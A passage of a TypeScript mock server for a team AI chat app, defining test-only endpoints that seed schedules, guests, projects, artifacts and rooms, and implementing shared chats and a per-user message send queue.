        // what its card lets runs save and send (server/src/chat/schedule-scope.ts): "saveFolder" and "lapsed" in the body
        ...(typeof body.saveFolder === 'string' ? { saveFolder: body.saveFolder, saveReaders: 30, saveLapsed: body.lapsed === true ? 'rules' as const : null,
          saveSources: [{ key: `user:${owner.id}`, kind: 'mine' as const, name: null }, { key: 'room:r1', kind: 'room' as const, name: '영업팀' }],
          personalSends: body.sends === true ? [{ name: '내 Notion', pins: ['일일 메모'] }] : [] } : {}) })
      // its run history (`runs`: how many, a run a day back from now, every `failEvery`th one failed; `unread`: the newest
      // run's answer not seen yet; `projectId`: the runs' chats are in that project), each run with its own chat
      const made = this.schedules[this.schedules.length - 1]!
      const n = typeof body.runs === 'number' ? body.runs : 0
      const runs: ScheduleRun[] = []
      for (let i = 0; i < n; i++) {
        const at = new Date(Date.now() - (i + 1) * 86400_000 + 3600_000).toISOString(), end = new Date(Date.parse(at) + (95 + i * 40) * 1000).toISOString()
        const failed = typeof body.failEvery === 'number' && i % body.failEvery === 0
        const chat: Chat = { id: uuidv7(), projectId: typeof body.projectId === 'string' ? body.projectId : null, title: `${made.title} · ${at.slice(0, 10)}`, engine: 'claude-code', model: null, createdAt: at, updatedAt: end, deletedAt: null, runState: 'idle',
          schedule: { id: made.id, title: made.title, templateId: made.templateId ?? null, outcome: failed ? 'failed' : 'succeeded' }, ...(i === 0 && body.unread === true ? { unseen: true as const } : {}), ...(failed ? { lastOutcome: 'error' as const } : {}) }
        this.chats.push(chat)
        runs.push({ id: uuidv7(), status: failed ? 'error' : 'done', startedAt: at, endedAt: end, chatId: chat.id, error: failed ? 'AI가 지금 답하지 못했어요. 잠시 뒤 다시 해 주세요.' : null })
      }
      if (n) {
        this.scheduleRuns.set(made.id, runs)
        const newest = runs[0]!
        Object.assign(made, { lastRunAt: newest.startedAt, lastChatId: newest.chatId, lastOutcome: newest.status === 'done' ? 'done' : 'error', lastOutcomeAt: newest.endedAt })
      }
    }
    else if (p === '/__test/schedule-review') {
      // a free-text task made before the schedule card: paused until its owner confirms it again
      const owner = this.users.find((u) => u.role === 'owner')!
      this.schedules.push({ userId: owner.id, id: uuidv7(), title: '아침 요약', prompt: '매일 아침 https://feeds.example.com/r/c2fsyxj5ltk4nzy1ndmy 를 읽고 users/olga/요약.md 에 정리해 줘.',
        repeat: 'daily', time: '09:00', weekday: null, day: null, date: null, projectId: null, enabled: false, resumeBlockedReason: null, nextRunAt: null, lastRunAt: null,
        lastChatId: null, needsReview: true, reviewSince: now() })
    }
    else if (p === '/__test/log') return Response.json(this.log)
    else if (p === '/__test/engine-requests') return Response.json(this.engineRequests)
    else if (p === '/__test/member-choice') this.memberChoice = MemberEngineChoice.parse(body)
    else if (p === '/__test/queue') {
      const chatId = String(body.chatId), position = Number(body.position)
      const assistant = this.messages.find(m => m.chatId === chatId && m.status === 'streaming')
      if (!assistant?.turnId || !Number.isInteger(position) || position < 0) return Response.json({ ok: false }, { status: 400 })
      this.queuePositions.set(chatId, position)
      this.publish({ type: 'queue.position', data: { chatId, messageId: assistant.id, turnId: assistant.turnId, position, epoch: this.epoch, revision: ++this.queueRevision } })
    }
    else if (p === '/__test/confidential') this.allConfidential = body.all === true
    // a chat made and last used at another time (`at`, an ISO instant), for the history's date groups
    // a chat.updated of a chat as it is, without Chat.forkParents (an older server's event, QA 11-27): the list keeps
    // the parents it knows (lib/forkTree.ts withForkParents). `title`: a rename in it.
    else if (p === '/__test/chat-updated-bare') {
      const chat = this.chats.find((x) => x.id === String(body.chatId))
      if (!chat) return Response.json({ ok: false }, { status: 404 })
      if (typeof body.title === 'string') chat.title = body.title
      const { forkParents: _p, ...bare } = chat
      const owner = this.chatOwners.get(chat.id)
      this.sharedSend((uid) => (!owner || uid === owner ? { type: 'chat.updated', data: { chatId: chat.id, change: 'updated', chat: bare } } : null))
    }
    else if (p === '/__test/chat-viewers') {
      this.chatWatcherIds.set(String(body.chatId), Array.isArray(body.ids) ? body.ids.map(String) : [])
    }
    else if (p === '/__test/chat-at') {
      const chat = this.chats.find((x) => x.id === String(body.chatId))
      if (!chat || typeof body.at !== 'string') return Response.json({ ok: false }, { status: 404 })
      chat.createdAt = body.at
      chat.updatedAt = body.at
    }
    else if (p === '/__test/people-say') {
      // someone else writes to people in a chat (a second window's words without one): {chatId, as (username), content, replyTo?, mentions?, attachments?}
      const chat = this.chats.find((x) => x.id === String(body.chatId))
      const u = this.users.find((x) => x.username === String(body.as))
      if (!chat || !u) return Response.json({ ok: false }, { status: 404 })
      // {count}: that many at once, "<content> 1", "<content> 2", … (a long history; no events: the page reads them)
      if (Number(body.count) > 1) {
        for (let i = 1; i <= Number(body.count); i++) this.peopleMsgs.push({ id: uuidv7(), chatId: chat.id, authorId: u.id, content: `${String(body.content)} ${i}`, mentions: [], clientId: uuidv7(), createdAt: now(), editedAt: null })
        return Response.json({ ok: true })
      }
      // {answerId}: a comment under that answer ('last': the chat's newest answer); none: on the chat (an old people message)
      const under = body.answerId === 'last' ? [...this.messages].reverse().find((m) => m.chatId === chat.id && m.role === 'assistant')?.id ?? null : (body.answerId ?? null) as string | null
      const pm = { id: uuidv7(), chatId: chat.id, authorId: u.id, content: String(body.content), mentions: (body.mentions ?? []) as string[], ...(body.replyTo ? { replyTo: body.replyTo as { kind: 'message' | 'people'; id: string } } : {}), ...(Array.isArray(body.attachments) ? { attachments: body.attachments as Attachment[] } : {}), clientId: uuidv7(), createdAt: now(), editedAt: null, answerId: under }
      for (const uid of pm.mentions) this.note(uid, { kind: 'chat_mention', chatId: chat.id, peopleId: pm.id, byId: u.id })
      this.peopleMsgs.push(pm)
      this.publish({ type: 'chat.people', data: { chatId: chat.id, change: 'created', message: { ...this.peopleOut(pm, '-'), canEdit: false, canDelete: false } } })
      return Response.json({ ok: true, id: pm.id })
    }
    else if (p === '/__test/people-chat') {
      const chat = this.chats.find((x) => x.id === String(body.chatId))
      if (!chat) return Response.json({ ok: false }, { status: 404 })
      const by = this.users.find((u) => u.username === String(body.by ?? 'olga')) ?? this.users[0]!
      this.peopleChats.add(chat.id)
      chat.shared = { kind: 'people', by: { id: by.id, name: by.name }, audience: Number(body.audience ?? 3), answering: null, mine: true, canDelete: true, canUpload: true }
    }
    else if (p === '/__test/speech') {
      this.settings.speechProvider = body.provider === 'openrouter' || body.provider === 'off' ? body.provider : 'local'
      this.speechKey = body.key ? { set: true, hint: 'mock', updatedAt: now() } : { set: false, hint: null, updatedAt: null }
      this.speechChosen = body.chosen !== false
    }
    else if (p === '/__test/transcribe-chats') return Response.json(this.transcribeChats)
    else if (p === '/__test/piece-languages') {
      if (typeof body.dropHint === 'boolean') this.pieceDropHint = body.dropHint
      return Response.json(this.pieceLanguages)
    }
    else if (p === '/__test/transcribe-progress') this.transcribeProgress = { message: String(body.message), progress: typeof body.progress === 'number' ? body.progress : null, ms: Number(body.ms ?? 3000), queuedMs: Number(body.queuedMs ?? 0) }
    else if (p === '/__test/ai-version') {
      // a stored version of a file that an AI answer saved (POST {path, by, chatId?}): `chatId` only where the server would
      // name the chat (the viewer may open it now: server/src/chat/version-chats.ts); without it, "by AI" alone.
      // `current: true`: the file as it is now is that AI save (its history's current entry)
      const path = String(body.path)
      if (body.current) {
        this.aiCurrent.set(path, typeof body.chatId === 'string' ? body.chatId : null)
        return Response.json({ ok: true })
      }
      const by = this.users.find((u) => u.id === String(body.by)) ?? this.users[0]!
      this.versions.push({
        id: uuidv7(), path, version: this.versions.filter((v) => v.path === path).length + 1, sha256: crypto.randomUUID().replace(/-/g, '').padEnd(64, '0'), size: 30,
        author: { id: by.id, name: by.name }, turnId: null, kind: 'edit', conflictPath: null, createdAt: now(), savedBy: { id: by.id, name: by.name }, savedTurnId: uuidv7(),
        ...(typeof body.chatId === 'string' ? { savedChatId: body.chatId } : {}),
      })
    }
    else if (p === '/__test/file') {
      // a team file for a test (POST {path, text} or {path, base64}); its folders are made too
      const path = String(body.path)
      const parts = path.split('/')
      for (let i = 1; i < parts.length; i++) { const d = parts.slice(0, i).join('/'); if (!this.files.has(d)) this.files.set(d, { type: 'folder', mtime: now() }) }
      this.putFile(path, typeof body.base64 === 'string' ? new Uint8Array(Buffer.from(body.base64, 'base64')) : String(body.text ?? ''))
    }
    else if (p === '/__test/rmdir') {
      // a folder gone from disk (moved away outside the app): its folder rows and rules stay
      const path = String(body.path)
      for (const k of [...this.files.keys()]) if (k === path || k.startsWith(path + '/')) this.files.delete(k)
    }
    else if (p === '/__test/download-only') {
      this.putFile(String(body.path), 'PK generated deck')
      this.downloadOnly.add(String(body.path))
    }
    else if (p === '/__test/artifact-doc') {
      // an artifact made from a template, saved as a team file (POST {path, kind?, title?, versions?, thumb?: base64}):
      // listed with its mark, its thumbnail through GET /api/files/thumb, opened by the viewer /a/<id>
      const path = String(body.path)
      const parts = path.split('/')
      for (let i = 1; i < parts.length; i++) { const d = parts.slice(0, i).join('/'); if (!this.files.has(d)) this.files.set(d, { type: 'folder', mtime: now() }) }
      const kind = (['slides', 'document', 'dashboard', 'page'] as const).find((k) => k === body.kind) ?? 'slides'
      const title = String(body.title ?? parts[parts.length - 1]!.replace(/\.[^.]+$/, ''))
      this.putFile(path, JSON.stringify({ format: 1, kind, title }))
      const me = this.users.find((u) => u.username === String(body.username ?? 'olga')) ?? this.users[0]!
      const n = Math.max(1, Number(body.versions ?? 1))
      // `pages`: the pages as the server's renderer drew them (a dashboard's static page, a document's print page)
      const given = Array.isArray(body.pages) ? (body.pages as unknown[]).map(String) : null
      // `text`: a document with its text fields (direct editing), drawn as its print page
      const text = kind === 'document' && body.text === true
      const versions = Array.from({ length: n }, (_, i) => ({ version: i + 1, messageId: null, askedBy: { id: me.id, name: me.name }, request: null, restoredFrom: null, createdAt: now(), slides: text ? [mockDocPage(title, mockDocBlocks())] : given ?? (kind === 'page' ? [] : [title, '이번 주 요약', '다음 주 계획'].map((x, k) => mockSlidePage(title, x, k))), ...(kind === 'page' ? { free: { type: 'react' as const, source: MOCK_FREE_PAGE, language: null } } : {}), ...(text ? { doc: mockDocBlocks() } : {}) }))
      const id = uuidv7().replace(/-/g, '').slice(0, 22)
      this.artifactDocs.push({ id, chatId: '', userId: me.id, title, path, createdAt: now(), versions, kind, ...(typeof body.thumb === 'string' ? { thumb: new Uint8Array(Buffer.from(body.thumb, 'base64')) } : {}), ...(body.confidential === true ? { confidential: true } : {}), ...(given || text ? { layout: kind === 'slides' ? 'fit' as const : 'scroll' as const } : {}), ...(body.sheetData && typeof body.sheetData === 'object' ? { sheetData: { savedAt: now(), ...(body.sheetData as Partial<ArtifactDocBoundData>) } as ArtifactDocBoundData } : {}) })
      return Response.json({ id })
    }
    else if (p === '/__test/artifact-doc-hold-over') {
      // the artifact's edit holds have lasted their 15 minutes (server/src/artifacts/edit-session.ts holdDoc: null)
      const d = this.artifactDocs.find((x) => x.id === String(body.id)) ?? fail('not_found', 404)
      d.holdOver = body.on !== false
      return Response.json({ ok: true })
    }
    else if (p === '/__test/artifact-doc-bump') {
      // someone else saves a new version meanwhile (POST {id, username?}): a direct Save on the older one is then stale
      const d = this.artifactDocs.find((x) => x.id === String(body.id)) ?? fail('not_found', 404)
      const who = this.users.find((u) => u.username === String(body.username ?? 'bob')) ?? this.users[0]!
      const last = d.versions[d.versions.length - 1]!
      d.versions.push({ ...last, version: d.versions.length + 1, askedBy: { id: who.id, name: who.name }, request: null, restoredFrom: null, createdAt: now() })
      return Response.json({ version: d.versions.length })
    }
    else if (p === '/__test/artifact') this.nextArtifact = { type: (['html', 'svg', 'react', 'mermaid'] as const).find((t) => t === body.type) ?? 'html', content: String(body.content) }
    else if (p === '/__test/skills') {
      // skill files: [{path, name, description}] (a name header each), e.g. skills/weekly.md or users/bob/skills/x.md
      for (const f of (body.files as { path: string; name: string; description?: string; title?: string }[]) ?? []) {
        for (let d = f.path.lastIndexOf('/'); d > 0; d = f.path.lastIndexOf('/', d - 1)) this.files.set(f.path.slice(0, d), this.files.get(f.path.slice(0, d)) ?? { type: 'folder', mtime: now() })
        this.putFile(f.path, `---\nname: ${f.name}\ndescription: ${f.description ?? ''}\n${f.title ? `metadata:\n  title: ${f.title}\n` : ''}---\n${f.name} steps\n`)
      }
    }
    // a guest in a place (a room of POST /__test/rooms, or a project by id or name; `also`: their other place): signs in as `${id}` / `${id} password 1`
    else if (p === '/__test/host-sign-in') {
      this.hostSignIn = body.on !== false
      return Response.json({ ok: true })
    }
    else if (p === '/__test/guest') {
      const id = String(body.id ?? 'gina')
      const pl = body.place as { kind: 'room' | 'project'; id?: string; name?: string }
      const placeId = pl.kind === 'project' ? (this.projects.find((x) => x.id === pl.id || x.name === pl.name) ?? fail('validation', 400, 'no such project')).id : String(pl.id)
      const u = this.addUser({ id, username: id, name: String(body.name ?? 'Gina'), role: 'guest', groupIds: [], localeChoice: (body.locale as Locale | undefined) ?? null }, `${id} password 1`)
      this.makeGuest(u, { kind: pl.kind, id: placeId }, (body.ai as GuestAiChoice | undefined) ?? { mode: 'none' }, String(body.invitedBy ?? 'olga'))
      // a removed guest (status disabled) and why they are not in their place; a Team AI whose account was deleted
      if (body.status === 'disabled') u.status = 'disabled'
      const g = this.guests.get(u.id)!
      if (body.out === 'left' || body.out === 'trashed' || body.out === 'gone') g.out = body.out
      if (body.teamAiGone === true) g.teamAiGone = true
      // Team AI's use this month (tokens) and whether the limit is used up
      if (typeof body.usedTokens === 'number') g.usedTokens = body.usedTokens
      if (body.aiUsedUp === true) g.aiUsedUp = true
      // left their place on their own (User.guest.leftThemselves: Admin says "Left", not "Removed")
      if (body.leftThemselves === true) g.leftThemselves = true
      // `also`: a place of the other kind besides (a guest in one group chat and one project)
      const also = body.also as { kind: 'room' | 'project'; id?: string; name?: string } | undefined
      if (also) {
        const alsoId = also.kind === 'project' ? (this.projects.find((x) => x.id === also.id || x.name === also.name) ?? fail('validation', 400, 'no such project')).id : String(also.id)
        g.also = { kind: also.kind, id: alsoId }
        this.putGuestIn(u, g.also)
      }
      return Response.json({ id: u.id })
    }
    // the team's tokens per answer the invite's "about N answers" uses ({tokens, from: 'team' | 'default'})
    else if (p === '/__test/answer-tokens') {
      this.answerTokens = { tokens: Number(body.tokens), from: body.from === 'team' ? 'team' : 'default' }
      return Response.json({ ok: true })
    }
    // a team AI account (an API key, checked), for the guest invite's Team AI choice
    else if (p === '/__test/team-credential') {
      const id = uuidv7()
      this.credentials.push({ id, kind: 'anthropic-api-key', label: String(body.label ?? 'Team Claude'), scope: 'team', owner: null, assignments: [], priority: this.credentials.length, disabled: false, state: 'ok', detail: null, hint: 'abcd', planType: null, expiresAt: null, limitedUntil: null, checkedAt: now(), lastUsedAt: null, spendLimit: { usd: null, tokens: null, action: 'warn' }, month: { usd: 0, tokens: 0, requests: 0 }, createdAt: now() })
      return Response.json({ id })
    }
    // POST /__test/invite-reason {token, reason, late?}: why an invite link does not work (InviteInfo.reason); late: only
    // once it is accepted (its maker lost access while the form was filled in: the accept is 410 with the reason)
    else if (p === '/__test/invite-reason') {
      const i = this.invites.find((x) => x.token === body.token) ?? fail('not_found', 404)
      if (body.late) (i as { lateReason?: string }).lateReason = String(body.reason)
      else (i as { deadReason?: string }).deadReason = String(body.reason)
    }
    else if (p === '/__test/guest-limit') {
      if ('guests' in body) this.guestCap = typeof body.guests === 'number' ? body.guests : null
      if ('seatsFull' in body) this.seatsFull = body.seatsFull === true
    }
    else if (p === '/__test/rooms') {
      // session markers (docs/DECISIONS.md): rooms as GET /api/rooms lists them (unread counts, "@", the AI waiting on
      // me); each one is sent like the server's room.updated
      this.rooms = (body.rooms as unknown[]).map((r) => Room.parse(r))
      for (const r of this.rooms) this.publish({ type: 'room.updated', data: { roomId: r.id, change: 'updated', room: r } })
    }
    else if (p === '/__test/make-project') {
      if (Array.isArray(body.stay)) this.makeProjectStay = new Set(body.stay as string[])
      if (Array.isArray(body.blocked)) this.makeProjectBlocked = new Set(body.blocked as string[])
      if (typeof body.hold === 'boolean') this.makeProjectHold = body.hold
      if (body.release === true) { const run = this.makeProjectHeld; this.makeProjectHeld = null; run?.() }
    }
    else if (p === '/__test/widening') this.widening = (body.items as unknown[]).map((x) => WideningAnswer.parse(x))
    else if (p === '/__test/share-changed') {
      // something changed since the last "confirm" (someone joined, lost access): its key is stale
      this.shareEpoch++
    }
    else if (p === '/__test/restrict') this.restricted.set(String(body.path), (body.users as string[]) ?? [])
    // a team project as another person made it (members only: the owner and admins are not in it unless chosen)
    else if (p === '/__test/project') {
      const by = this.users.find((u) => u.id === String(body.by ?? 'bob')) ?? fail('validation', 400, 'no such person')
      // `personal`: one of `by`'s personal projects (users/<by>/projects/<name>, no members)
      const personal = body.personal === true
      const parent = personal ? `users/${by.id}/projects` : 'projects'
      const folderPath = `${parent}/${String(body.name)}`
      for (const d of [...(personal ? [`users/${by.id}`] : []), parent, folderPath]) if (!this.files.has(d)) this.files.set(d, { type: 'folder', mtime: now() })
      if (!personal) this.projectMembers.set(folderPath, { creator: by.id, participants: (body.participants as { subjectType: 'group' | 'user'; subjectId: string }[] | undefined) ?? [], version: 1 })
      const pr: Project = { id: uuidv7(), name: String(body.name), folderPath, instructions: String(body.instructions ?? ''), createdBy: { id: by.id, name: by.name }, createdAt: now(), canEdit: true }
      this.projects.push(pr)
      // made before the update to members-only projects (the card on Admin › Home, GET /api/projects/update-notice)
      if (body.beforeUpdate === true) this.beforeUpdate.add(pr.id)
      for (const [name, text] of Object.entries((body.files as Record<string, string> | undefined) ?? {})) this.putFile(`${folderPath}/${name}`, text)
      // a chat of the caller there (`chatsOf`: whose, by id; their own chats stay theirs, also after they lose it)
      for (const [uid, title] of (body.chats as [string, string][] | undefined) ?? []) {
        const chat: Chat = { id: uuidv7(), projectId: pr.id, title, engine: 'claude-code', model: null, createdAt: now(), updatedAt: now(), deletedAt: null, runState: 'idle' }
        this.chats.push(chat)
        this.chatOwners.set(chat.id, uid)
      }
      return Response.json({ id: pr.id })
    }
    // a team project folder's other settings (ProjectAccess.otherRules) and how many inside a non-member may not read
    else if (p === '/__test/project-rules') {
      const pm = this.projectMembers.get(String(body.folder)) ?? fail('not_found', 404)
      pm.others = (body.others as NonNullable<typeof pm.others> | undefined) ?? []
      if (typeof body.hidden === 'number') pm.hidden = body.hidden
      pm.version++
    }
    // a trashed project's folder purged from the trash: restoring it is refused (409 project_folder_purged)
    else if (p === '/__test/project-purge') this.trashedProjects.set(String(body.id), null)
    // a stored notice that someone joined a project (inbox), for `to`
    else if (p === '/__test/project-joined') this.note(String(body.to), { kind: 'project_joined', joinerId: String(body.joiner), projectId: String(body.projectId) })
    else if (p === '/__test/managed') this.pluginManaged.add(String(body.path))
    else if (p === '/__test/revoke') {
      // like the server after a folder-rule change: the folder is gone for everyone, who get an access_changed notice
      this.revoked.add(String(body.path))
      this.publish({ type: 'notice', data: { level: 'info', code: 'access_changed', message: String(body.path), access: { places: [{ name: String(body.path).slice(String(body.path).lastIndexOf('/') + 1), change: 'lost' }] } } })
    }
    return Response.json({ ok: true })
  }

  // ---------------- shared project chats (docs/DECISIONS.md "Shared project chats") ----------------
  // Like server/src/chat/shared.ts, short, as one layer over the handlers above (installSharedChats, run once when the
  // mock is made). A project's setting (PATCH /api/projects/:id {shareChats}; 409 project_personal / safe_ops /
  // project_in_trash), its audience (the active people who can read its folder) and its shared chats (not in the trash);
  // a chat made in a project whose setting is on is a shared chat. Each viewer gets their own Chat.shared (who made it,
  // the audience, `answering`: someone else's turn, `waiting` while its read card is open; `mine`: made it or wrote in it;
  // `canDelete`: its creator or a project editor). GET /api/chats has the shared chats I wrote in; ?projectId= every shared
  // chat of the project I can see. A turn there is a short scripted one of its sender: its deltas, steps, cards and end go
  // to that person's windows only, chat.updated to everyone who sees the chat (each their own view). "readcard" in the
  // message: the read card (읽고 공유하기 / 읽지 않기) for finance/2026/q3.csv before the answer; "hold": the answer waits
  // until POST /__test/shared-release {chatId?}. The refusals: 409 shared_chat_busy / safe_ops / shared_chat_upload (an
  // upload of the person's own folder) / shared_chat_move, 403 shared_chat_creator / shared_chat_runner /
  // shared_chat_own_messages / shared_chat_manage / shared_upload_read_only. A file from the computer is saved in the
  // project folder (saveShared).
  // The trash ("Shared project chats: the trash and live lists"): a shared chat is in its creator's and in the deleter's,
  // while they may restore it; deleting the project moves its shared chats to their creators' trash as chats of theirs
  // (unshared, without project; one whose creator cannot see the project goes for good), and the others hear they are
  // gone. POST /__test/revoke tells whoever stops seeing a shared chat (chat.updated 'deleted' with no chat).
  sharedChats = new Map<string, { by: { id: string; name: string }; projectId: string; runner: string | null; waiting: boolean }>()
  /** who made each chat made here: a chat of one person is theirs alone, like chatFor (the handlers above have no owners) */
  chatOwners = new Map<string, string>()
  /** who put each shared chat in the trash (chats.deleted_by) */
  sharedDeletedBy = new Map<string, string>()
  sharedHolds = new Map<string, () => void>()
  /** who has messages waiting in each shared chat and since when (server/src/chat/shared-waiting.ts; PUT
   * /api/chats/:id/waiting): a send while someone else waited longer is refused (409 shared_chat_next) */
  sharedWaitingPlaces = new Map<string, Map<string, { since: number; seen: number; count: number }>>()
  /** the waiting places of a chat still refreshed within 45 s */
  freshWaiting(chatId: string): Map<string, { since: number; seen: number; count: number }> {
    const places = this.sharedWaitingPlaces.get(chatId) ?? new Map()
    for (const [id, p] of places) if (Date.now() - p.seen > 45_000) places.delete(id)
    return places
  }
  /** Chat.shared.waiting for `viewer`: how many other people have messages waiting */
  othersWaiting(chatId: string, viewer: string): { waiting?: number } {
    const n = [...this.freshWaiting(chatId).keys()].filter((id) => id !== viewer).length
    return n ? { waiting: n } : {}
  }
  /** (the layer is in place; set while the mock is made, after the handlers above) */
  readonly sharedInstalled = this.installSharedChats()

  // ---------------- messages waiting for the running answer (docs/decisions/20261207-server-send-queue.md) ----------------
  /** each person's waiting messages per chat (key `<chatId>:<userId>`), like server/src/chat/send-queue.ts: sent by the
   * mock as ONE message through its own sendMessage when the chat's answer ends */
  sendQueues = new Map<string, MockQueue>()
  /** the mock's own send of waiting messages is on its way (not refused for waiting behind itself) */
  queueSending = false
  readonly sendQueueInstalled = this.installSendQueue()

  /** my queue in a chat as the contract says it (only ever to me) */
  queueView(chatId: string, userId: string): ChatQueue {
    const q = this.sendQueues.get(`${chatId}:${userId}`)
    return { chatId, items: (q?.items ?? []).map(({ attachmentIds: _a, after: _f, ...it }) => it), paused: q?.items.length ? q.paused : null, error: q?.items.length ? q.error : null }
  }
  /** chat.queue to the author's own windows only (never anyone else's) */
  queueChanged(chatId: string, userId: string) {
    const queue = this.queueView(chatId, userId)
    this.sharedSend((uid) => (uid === userId ? { type: 'chat.queue', data: { chatId, queue } } : null))
    // a shared chat: the others' count of people waiting (Chat.shared.waiting) may have changed; never what or whose
    const chat = this.sharedChats.has(chatId) ? this.chats.find((c) => c.id === chatId && !c.deletedAt) : undefined
    if (chat) this.publish({ type: 'chat.updated', data: { chatId, change: 'updated', chat } })
  }
  /** nothing runs in the chat (no answer streaming, nobody's turn in a shared chat) */
  queueChatFree(chatId: string) {
    return !this.messages.some((m) => m.chatId === chatId && m.status === 'streaming') && !this.sharedChats.get(chatId)?.runner
  }
  /** The chat is free: the first in line whose messages may go sends them (one editing holds only their own). */
  queuePump(chatId: string) {
    if (!this.queueChatFree(chatId)) return
    const now = Date.now()
    const next = [...this.sendQueues.values()].filter((q) => q.chatId === chatId && q.items.length && !q.paused && !(q.editingUntil && q.editingUntil > now)).sort((a, b) => a.since - b.since)[0]
    if (next) this.queueSend(next)
  }
  /** The waiting messages under one lead go as one message (texts joined by a blank line, attachments together), with
   * the clientMessageId `<first id>.<count>`, through the mock's normal send as the person. */
  queueSend(q: MockQueue) {
    const user = this.users.find((u) => u.id === q.userId)
    if (!user) return
    const lead = q.items[0]!.lead
    const take: MockQueued[] = []
    for (const it of q.items) { if (it.lead !== lead) break; take.push(it) }
    const text = take.map((i) => i.content).filter((c) => c.trim()).join('\n\n')
    const content = lead ? `${lead}\n\n${text}` : text
    const attachmentIds = [...new Set(take.flatMap((i) => i.attachmentIds))]
    q.items = q.items.slice(take.length)
    // a send moves the sender to the back of the line while more of theirs wait
    q.since = Date.now()
    this.queueSending = true
    try {
      const out = this.handlers.sendMessage!({ user, params: { id: q.chatId }, query: {}, req: new Request('http://mock.local/'), body: { content, attachmentIds, clientMessageId: `${take[0]!.id}.${take.length}`, ...(take[0]!.after ? { after: take[0]!.after } : {}), ...(take.find((i) => i.replyTo)?.replyTo ? { replyTo: take.find((i) => i.replyTo)!.replyTo } : {}), ...(take.some((i) => i.mentions?.length) ? { mentions: [...new Set(take.flatMap((i) => i.mentions ?? []))] } : {}) } }) as { body: { userMessage: Message | null; assistantMessage: Message } }
      // like the server (runtime.ts): the question and its answer to my windows, which did not send it themselves
      if (out.body.userMessage) this.publish({ type: 'message.created', data: { chatId: q.chatId, message: out.body.userMessage } })
      this.publish({ type: 'message.created', data: { chatId: q.chatId, message: out.body.assistantMessage } })
    } catch (e) {
      // someone else's turn began a moment ago (409): they wait for its end again; any other refusal pauses them with why
      if (e instanceof Fail && e.status === 409) q.items = [...take, ...q.items]
      else {
        q.items = [...take, ...q.items]
        q.paused = 'error'
        q.error = e instanceof Error ? e.message : 'not sent'
      }
    } finally {
      this.queueSending = false
    }
    this.queueChanged(q.chatId, q.userId)
  }
  /** An answer ended: the asker's own stopped or failed answer pauses their messages, unless they called stop-sends for
   * it; then whoever is next goes when the chat is free. */
  queueAnswerEnded(chatId: string, answer: Message) {
    const asker = this.messages.find((m) => m.id === answer.parentId)?.author?.id
    for (const q of this.sendQueues.values()) {
      if (q.chatId !== chatId) continue
      const anyway = q.stopAnswer === answer.id
      if (q.stopAnswer === answer.id) q.stopAnswer = null
      if (q.userId !== asker || !q.items.length || q.paused || anyway) continue
      // their own next answer already runs (an Edit, a Regenerate): the messages wait for that one instead
      if (!this.queueChatFree(chatId)) continue
      if (answer.status === 'stopped' || answer.status === 'error') {
        q.paused = answer.status
        q.error = null
        this.queueChanged(chatId, q.userId)
      }
    }
    this.queuePump(chatId)
  }

  private installSendQueue() {
    const h = this.handlers
    const chatOf = (id: string) => { const c = this.chats.find((x) => x.id === id && !x.deletedAt); if (!c) fail('not_found', 404); return c! }
    const mine = (chatId: string, userId: string): MockQueue => {
      const key = `${chatId}:${userId}`
      let q = this.sendQueues.get(key)
      if (!q) this.sendQueues.set(key, (q = { chatId, userId, items: [], paused: null, error: null, since: Date.now(), editingUntil: null, stopAnswer: null }))
      return q
    }
    const add = (q: MockQueue, b: AddQueuedBodyT, at = now()) => {
      if (q.items.some((i) => i.id === b.id)) return
      if (q.items.length >= (b.upload ? 50 : 10)) fail('conflict', 409, 'too many waiting', undefined, { reason: 'queue_full' })
      const attachments = (b.attachmentIds ?? []).map((id) => this.attachments.get(id)).filter(Boolean).map((a) => { const { data: _d, ...rest } = a!; return rest })
      if (!q.items.length) q.since = Date.now()
      q.items.push({ id: b.id, content: b.content, attachments, attachmentIds: attachments.map((a) => a.id), createdAt: b.createdAt ?? at, ...(b.lead ? { lead: b.lead } : {}), ...(b.provenance ? { provenance: b.provenance } : {}), ...(b.after ? { after: b.after } : {}), ...(b.replyTo ? { replyTo: b.replyTo } : {}), ...(b.mentions?.length ? { mentions: b.mentions } : {}) })
    }
    h.listQueued = (c) => { chatOf(c.params.id!); return this.queueView(c.params.id!, c.user.id) }
    h.addQueued = (c) => {
      const chatId = c.params.id!
      chatOf(chatId)
      const q = mine(chatId, c.user.id)
      const b = c.body as AddQueuedBodyT
      const again = q.items.some((i) => i.id === b.id)
      add(q, b)
      // an upload of a browser's old stored queue never sends by itself; a message typed now means "send when done"
      if (!again) {
        if (b.upload) { if (!q.paused) q.paused = 'away' }
        else { q.paused = null; q.error = null }
      }
      this.queueChanged(chatId, c.user.id)
      this.queuePump(chatId)
      return { status: 201, body: this.queueView(chatId, c.user.id) }
    }
    h.editQueued = (c) => {
      const q = mine(c.params.id!, c.user.id)
      const it = q.items.find((i) => i.id === c.params.itemId) ?? fail('not_found', 404)
      it.content = (c.body as { content: string }).content
      this.queueChanged(c.params.id!, c.user.id)
      return this.queueView(c.params.id!, c.user.id)
    }
    h.removeQueued = (c) => {
      const q = mine(c.params.id!, c.user.id)
      q.items = q.items.filter((i) => i.id !== c.params.itemId)
      this.queueChanged(c.params.id!, c.user.id)
      return this.queueView(c.params.id!, c.user.id)
    }
    h.sendQueuedNow = (c) => {
      const chatId = c.params.id!
      chatOf(chatId)
      const q = mine(chatId, c.user.id)
      const extra = (c.body as { extra?: AddQueuedBodyT }).extra
      if (extra) add(q, extra)
      q.paused = null
      q.error = null
      this.queueChanged(chatId, c.user.id)
      this.queuePump(chatId)
      return this.queueView(chatId, c.user.id)
    }
    h.queueEditing = (c) => {
      const q = mine(c.params.id!, c.user.id)
      const itemId = (c.body as { itemId: string | null }).itemId
      q.editingUntil = itemId ? Date.now() + 90_000 : null
      // the edit ended: what it held may go now
      if (!itemId) this.queuePump(c.params.id!)
      return { status: 204, body: null }
    }
    h.queueStopSends = (c) => {
      const running = this.messages.find((m) => m.chatId === c.params.id && m.status === 'streaming')
      if (running) mine(c.params.id!, c.user.id).stopAnswer = running.id
      return { status: 204, body: null }
    }
    // an answer's end, however it ended (each path publishes message.done): looked at once the turn's own clean-up ran
    // a shared chat, first queued first sent: a send of mine while someone else's messages wait unpaused is refused
    // (409 shared_chat_next, naming nobody; the page then queues it), and the others count them in Chat.shared.waiting
    const others = (chatId: string, me: string) => [...this.sendQueues.values()].filter((q) => q.chatId === chatId && q.userId !== me && q.items.length && !q.paused)
    const baseSend = h.sendMessage!
    h.sendMessage = (c) => {
